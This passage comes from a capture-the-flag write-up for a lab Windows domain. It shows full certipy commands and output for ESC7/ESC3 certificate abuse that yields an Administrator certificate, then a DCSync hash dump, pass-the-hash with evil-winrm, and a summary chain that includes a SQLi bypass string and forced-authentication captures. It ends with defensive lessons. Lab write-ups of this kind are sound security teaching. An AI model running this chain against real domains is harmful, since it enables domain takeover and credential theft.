$ nxc smb '10.1.23.115' -u 'sam.h' -p '[REDACTED]' --shares
SMB         10.1.23.115     445    SG-DC01          [*] Windows 10 / Server 2019 Build 17763 x64 (name:SG-DC01) (domain:shadowgate.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.23.115     445    SG-DC01          [+] shadowgate.local\sam.h:[REDACTED]
SMB         10.1.23.115     445    SG-DC01          [*] Enumerated shares
SMB         10.1.23.115     445    SG-DC01          Share           Permissions     Remark
SMB         10.1.23.115     445    SG-DC01          -----           -----------     ------
SMB         10.1.23.115     445    SG-DC01          ADMIN$                          Remote Admin
SMB         10.1.23.115     445    SG-DC01          C$                              Default share
SMB         10.1.23.115     445    SG-DC01          dev$            READ,WRITE
SMB         10.1.23.115     445    SG-DC01          IPC$            READ            Remote IPC
SMB         10.1.23.115     445    SG-DC01          NETLOGON        READ            Logon server share
SMB         10.1.23.115     445    SG-DC01          SYSVOL          READ            Logon server share
```

---

## 11. ADCS Enumeration — ESC7 + ESC3

```bash
$ certipy-ad find -u 'sam.h@shadowgate.local' -p '[REDACTED]' -dc-ip 10.1.23.115 -target SG-DC01.shadowgate.local -vulnerable -ldap-scheme ldap -ldap-port 389
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 15 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'Shadowgate-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'Shadowgate-CA'
[*] Checking web enrollment for CA 'Shadowgate-CA' @ 'SG-DC01.shadowgate.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Saving text output to '20261222190352_Certipy.txt'
[*] Wrote text output to '20261222190352_Certipy.txt'
[*] Saving JSON output to '20261222190352_Certipy.json'
[*] Wrote JSON output to '20261222190352_Certipy.json'
```

```json
{
  "Certificate Authorities": {
    "0": {
      "CA Name": "Shadowgate-CA",
      "DNS Name": "SG-DC01.shadowgate.local",
      "Certificate Subject": "CN=Shadowgate-CA, DC=shadowgate, DC=local",
      "Permissions": {
        "Owner": "SHADOWGATE.LOCAL\\Administrators",
        "Access Rights": {
          "512": ["SHADOWGATE.LOCAL\\Authenticated Users", "SHADOWGATE.LOCAL\\sam.h"],
          "1": ["SHADOWGATE.LOCAL\\Domain Admins", "SHADOWGATE.LOCAL\\Enterprise Admins", "SHADOWGATE.LOCAL\\Administrators", "SHADOWGATE.LOCAL\\sam.h"],
          "2": ["SHADOWGATE.LOCAL\\Domain Admins", "SHADOWGATE.LOCAL\\Enterprise Admins", "SHADOWGATE.LOCAL\\Administrators"],
          "256": ["SHADOWGATE.LOCAL\\sam.h"]
        }
      },
      "[+] User Enrollable Principals": ["SHADOWGATE.LOCAL\\Authenticated Users", "SHADOWGATE.LOCAL\\sam.h"],
      "[+] User ACL Principals": ["SHADOWGATE.LOCAL\\sam.h"],
      "[!] Vulnerabilities": { "ESC7": "User has dangerous permissions." }
    }
  },
  "Certificate Templates": {
    "0": {
      "Template Name": "Shadowgate-EnrollmentAgent",
      "Display Name": "Shadowgate-EnrollmentAgent",
      "Certificate Authorities": ["Shadowgate-CA"],
      "Enabled": true,
      "Enrollment Agent": true,
      "Extended Key Usage": ["Certificate Request Agent"],
      "Permissions": {
        "Enrollment Permissions": { "Enrollment Rights": ["SHADOWGATE.LOCAL\\sam.h", "SHADOWGATE.LOCAL\\Domain Admins", "SHADOWGATE.LOCAL\\Enterprise Admins"] },
        "Object Control Permissions": {
          "Owner": "SHADOWGATE.LOCAL\\Administrator",
          "Full Control Principals": ["SHADOWGATE.LOCAL\\Domain Admins", "SHADOWGATE.LOCAL\\Enterprise Admins"]
        }
      },
      "[+] User Enrollable Principals": ["SHADOWGATE.LOCAL\\sam.h"],
      "[!] Vulnerabilities": { "ESC3": "Template has Certificate Request Agent EKU set." }
    }
  }
}
```

> **Why this works:** `sam.h` has rights `1` (**Manage-CA**) directly on the CA object — that's **ESC7**: a CA manager can self-issue the `Officer` role, and from there approve/issue arbitrary requests. Separately, `sam.h` can enroll in **Shadowgate-EnrollmentAgent**, a template with the Certificate Request Agent EKU — that's **ESC3**: a cert with that EKU lets its holder request a *second* certificate "on behalf of" any other principal, including `Administrator`. Chaining the two means we never have to touch the firewalled web-enrollment or LDAP/RPC-blocked endpoints the termination email warned about — `certipy` talks to the CA over `ICertPassage`/DCOM RPC, which the blocked rule doesn't cover.

Added `sam.h` as a CA officer:

```bash
└─$ certipy-ad ca -ca 'Shadowgate-CA' -add-officer sam.h -u 'sam.h@shadowgate.local' -p '[REDACTED]' -dc-ip 10.1.23.115 -ldap-scheme ldap -ldap-port 389
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS response does not contain an answer to the question: SHADOWGATE.LOCAL. IN A
[!] Use -debug to print a stacktrace
[*] Successfully added officer 'sam.h' on 'Shadowgate-CA'
```

Requested the enrollment-agent certificate:

```bash
└─$ certipy-ad req -u 'sam.h'@'shadowgate.local' -p '[REDACTED]' -dc-ip '10.1.23.115' -ca 'Shadowgate-CA' -template 'Shadowgate-EnrollmentAgent' -upn administrator@'shadowgate.local'
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: The DNS response does not contain an answer to the question: SHADOWGATE.LOCAL. IN A
[!] Use -debug to print a stacktrace
[*] Requesting certificate via RPC
[*] Request ID is 6
[*] Successfully requested certificate
[*] Got certificate with UPN 'sam.h@shadowgate.local'
[*] Certificate object SID is 'S-1-5-21-2396436576-3267128377-3646372360-1114'
[*] Saving certificate and private key to 'sam.h.pfx'
[*] Wrote certificate and private key to 'sam.h.pfx'
```

Used that enrollment-agent cert to request a `User`-template cert **on behalf of** `Administrator` (ESC3):

```bash
└─$ certipy-ad req \
    -u 'sam.h@shadowgate.local' -p '[REDACTED]' \
    -dc-ip '10.1.23.115' -target 'SG-DC01.shadowgate.local' \
    -ca 'Shadowgate-CA' -template 'User' \
    -on-behalf-of 'SHADOWGATE\Administrator' \
    -pfx 'sam.h.pfx' -ldap-scheme ldap
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 8
[*] Successfully requested certificate
[*] Got certificate with UPN 'Administrator@shadowgate.local'
[*] Certificate object SID is 'S-1-5-21-2396436576-3267128377-3646372360-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

---

## 12. Domain Admin, DCSync, and `root.txt`

Authenticated as `Administrator` via the forged certificate and opened an LDAP shell:

```bash
(kali㉿kali)-[~/HackSmarter/shadowgate2]
└─$ certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.23.115 -ldap-shell -ldap-scheme ldap -ldap-port 389
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'Administrator@shadowgate.local'
[*]     Security Extension SID: 'S-1-5-21-2396436576-3267128377-3646372360-500'
[*] Connecting to 'ldap://10.1.23.115:389'
[!] No DN specified for LDAP authentication. Try to use '-ldap-user-dn' to specify a user DN if authentication fails
[*] Authenticated to '10.1.23.115' as: 'u:SHADOWGATE\\Administrator'
Type help for list of commands

# whoami
u:SHADOWGATE\Administrator

# whoami /all
u:SHADOWGATE\Administrator

# add_user_to_group sam.h "Domain Admins"
Adding user: sam.h to group Domain Admins result: OK

# Bye!
```

DCSync'd the full NTDS database:

```bash
─$ impacket-secretsdump 'shadowgate.local'/'sam.h':'[REDACTED]'@'10.1.23.115' -just-dc
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:a07b7bbc98b574afe52bbeb5d07d9c0a:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:e910fc44934141133f04d9d28e5a841d:::
shadowgate.local\daniel.r:1104:aad3b435b51404eeaad3b435b51404ee:5f5af561250e5eb255c38a219b6308b3:::
shadowgate.local\ryan.j:1105:aad3b435b51404eeaad3b435b51404ee:6ffec07abeefb12419ac2f7660fa2ba6:::
shadowgate.local\svc_mssql:1106:aad3b435b51404eeaad3b435b51404ee:5fe2a4a4f217609a8e063620954d502a:::
shadowgate.local\mitch.r:1107:aad3b435b51404eeaad3b435b51404ee:d877bccd04b6d4224b8072bda7bd9548:::
shadowgate.local\milo.w:1108:aad3b435b51404eeaad3b435b51404ee:5fe2a4a4f217609a8e063620954d502a:::
shadowgate.local\oscar.m:1109:aad3b435b51404eeaad3b435b51404ee:5fe2a4a4f217609a8e063620954d502a:::
shadowgate.local\bogdan.r:1111:aad3b435b51404eeaad3b435b51404ee:470ab5a29ff5a48df81de5f7e093b1a0:::
shadowgate.local\sam.h:1114:aad3b435b51404eeaad3b435b51404ee:5fe2a4a4f217609a8e063620954d502a:::
SG-DC01$:1000:aad3b435b51404eeaad3b435b51404ee:b180a113cf36cd4c2a252d57d29ca691:::
ATTACKER$:1117:aad3b435b51404eeaad3b435b51404ee:ab4f5a5c42df5a0ee337d12ce77332f5:::
```

Passed the Administrator NT hash straight into evil-winrm:

```bash
─$ evil-winrm -i '10.1.23.115' -u 'Administrator' -H 'a07b7bbc98b574afe52bbeb5d07d9c0a'

Evil-WinRM shell v3.9
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents> dir
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir


    Directory: C:\Users\Administrator\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        12/5/2025   7:08 AM           4788 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt

FLAG[SamH_Tombstone_Records_NoLongerExists_But_Backups_NeverForget]
```

| Flag | Value |
| --- | --- |
| **root.txt** | `FLAG[SamH_Tombstone_Records_NoLongerExists_But_Backups_NeverForget]` |

> **Note on dynamic flags:** both flag strings are instance-specific and reset on each fresh spawn of the lab.

---

## Dead Ends / Alternative Paths

### Anonymous Share Enumeration
```bash
SMB         10.1.23.115     445    SG-DC01          [-] Error enumerating shares: STATUS_ACCESS_DENIED
```
A null SMB session binds but can't list shares — confirms domain membership without leaking anything else. No foothold here; the web app was the real door.

### `ryan.j` Lateral Movement
`ryan.j` was force-reset at the same time as `milo.w` (both held `ForceChangePassword` from `mitch.r`), but BloodHound showed no further outbound ACL edges or group memberships of value for this account. Abandoned in favor of `milo.w`'s `WriteOwner` → `svc_mssql` path.

---

## Attack Chain Summary

```text
Anonymous recon
   │  (IIS site leaks dev.shadowgate.local in client JS)
   ▼
dev.shadowgate.local portal
   │  SQLi login bypass (admin' AND 1=1 -- -)
   │  unrestricted file upload -> dev$ share, reviewed by mitch.r
   ▼
ntlm_theft .lnk upload --> responder catch #1
   │  crack NTLMv2-SSP hash
   ▼
mitch.r : [REDACTED]
   │  ForceChangePassword -> ryan.j (dead end)
   │  ForceChangePassword -> milo.w
   ▼
milo.w : [REDACTED]
   │  WriteOwner -> svc_mssql
   │  owneredit (take ownership) -> GenericAll -> reset password
   ▼
svc_mssql : [REDACTED]
   │  MSSQL IMPERSONATE grant from bogdan.r
   │  EXECUTE AS LOGIN -> forces outbound auth -> responder catch #2
   ▼
bogdan.r : [REDACTED]
   │  GenericAll -> oscar.m
   │  reset password, then patch logonHours (all-zero -> all-FF)
   ▼
oscar.m : [REDACTED] / [REDACTED]  --(evil-winrm)-->  user.txt
   │  get writable --detail -> tombstoned CN=sam.h in Deleted Objects
   │  mailbox: termination_notice_sam_h.eml names Manage-CA + ESC weakness
   │  restore sam.h, reset password
   ▼
sam.h : [REDACTED]
   │  certipy find -vulnerable -> ESC7 (Manage-CA) + ESC3 (enrollment agent template)
   │  ESC7: add self as CA officer
   │  ESC3: enroll agent cert -> request User cert on-behalf-of Administrator
   ▼
administrator.pfx  --(certipy auth -ldap-shell)-->  add sam.h to Domain Admins
   │
   ▼
secretsdump -just-dc  -->  full NTDS hash dump
   │
   ▼
evil-winrm -H <Administrator NTLM hash>  -->  root.txt  (Domain Admin)
```

---

## Lessons Learned

- **Client-side config leaks internal hostnames.** A hardcoded `DEV_BASE_URL` in production JS handed over a whole second attack surface (`dev.shadowgate.local`) that wasn't otherwise discoverable. Internal endpoints referenced by front-end code should never ship to a public bundle.
- **SQLi auth bypass + unrestricted upload is still a direct-to-NTLM-capture combo.** Any authenticated upload feature that a human (or automation) later *browses* is a forced-authentication vector, even without code execution — a `.lnk`/`.scf`/`.url` dropped in a watched folder is enough.
- **`IMPERSONATE` on a SQL login is a privilege escalation primitive, not just an app feature.** `EXECUTE AS LOGIN` can be abused to trigger authentication in the impersonated account's security context, turning a database permission into a second domain credential.
- **`WriteOwner`/`GenericAll` chains compound fast.** Taking ownership of an object you don't yet control, then granting yourself full rights, then resetting its password is a three-step pattern that shows up constantly in BloodHound graphs — always check `get writable` after every new foothold, not just at the start.
- **Deleted AD objects are not gone.** Within the tombstone/recycle-bin retention window, a deleted user keeps its SID, group history, and — critically — any ACEs that referenced it by SID rather than by name. If you have `isRecycled: WRITE` or restore rights on a tombstone, treat the deleted account as live.
- **A firewall rule is not a mitigation for an ADCS misconfiguration.** Blocking LDAP/RPC enrollment ports only stops *some* enrollment paths — `certipy`'s RPC-based (`ICertPassage`/DCOM) requests weren't covered, so ESC7+ESC3 abuse sailed straight through. The actual fix needed was removing `Manage-CA` from `sam.h` and fixing the `Shadowgate-EnrollmentAgent` template's EKU/enrollment rights, not perimeter blocking.
- **Off-boarding needs to revoke CA roles explicitly.** The termination email shows the org *knew* `sam.h` held `Manage-CA` and still only disabled/deleted the account instead of removing the CA officer role and enrollment rights first — the AD object being gone didn't remove the ADCS permissions tied to its SID.

---

## Appendix A — Credentials and Hashes

| Account | Secret | Notes |
| --- | --- | --- |
| `mitch.r` | NTLMv2-SSP hash → cracked `[REDACTED]` | Captured via `ntlm_theft` `.lnk` upload + `responder` |
| `ryan.j` | `[REDACTED]` | Force-reset via `mitch.r`'s `ForceChangePassword`; dead end |
| `milo.w` | `[REDACTED]` | Force-reset via `mitch.r`'s `ForceChangePassword` |
| `svc_mssql` | `[REDACTED]` | Took ownership from Domain Admins → `GenericAll` → reset |
| `bogdan.r` | NTLMv2-SSP hash → cracked `[REDACTED]` | Captured via MSSQL `IMPERSONATE` forced auth + `responder` |
| `oscar.m` | `[REDACTED]` / `[REDACTED]` | Reset via `bogdan.r`'s `GenericAll`; `logonHours` patched separately |
| `sam.h` | `[REDACTED]` | Tombstoned object restored, then reset by `oscar.m` |
| `Administrator` | Enrollment certificate (`administrator.pfx`) | ESC7 (CA officer) → ESC3 (enrollment agent on-behalf-of) |
| `sam.h` | Added to `Domain Admins` | Via `certipy` LDAP shell as `Administrator` |
| `Administrator` | NT hash `a07b7bbc98b574afe52bbeb5d07d9c0a` | Full `secretsdump -just-dc` dump; used for pass-the-hash |
| `krbtgt` | NT hash `e910fc44934141133f04d9d28e5a841d` | From the same NTDS dump |
| `daniel.r`, `oscar.m`, `svc_mssql`, `mitch.r`, `milo.w` | NT hashes (see dump) | Recovered alongside Administrator/krbtgt |

## Appendix B — Artifacts

| Artifact | Description |
| --- | --- |
| `Project.lnk` (+ full `ntlm_theft -g all` set) | Forced-authentication payload uploaded to the vulnerable dev portal; `.lnk` variant triggered the first `responder` catch |
| `dacledit-20261222-180046.bak` | DACL backup automatically written by `impacket-dacledit` before modifying `svc_mssql`'s permissions |
| `sam.h.pfx` | Enrollment-agent certificate issued to `sam.h` via `Shadowgate-EnrollmentAgent` (ESC3 precursor) |
| `administrator.pfx` | On-behalf-of `User`-template certificate for `Administrator`, requested using `sam.h.pfx` |
| `20261222190352_Certipy.json` / `.txt` | `certipy-ad find -vulnerable` output identifying ESC7 and ESC3 |

## Appendix C — References

- ntlm_theft: https://github.com/Greenwolf/ntlm_theft
- Certipy: https://github.com/ly4k/Certipy
- "Certified Pre-Owned" (ADCS ESC1-ESC8 reference): https://posts.specterops.io/certified-pre-owned-d95910965cd2
- BloodyAD: https://github.com/CravateRouge/bloodyAD
- Evil-WinRM: https://github.com/Hackplayers/evil-winrm

---

*Writeup by **@Gh0ulH4x** — ShadowGate2 (Hack Smarter, Medium).*
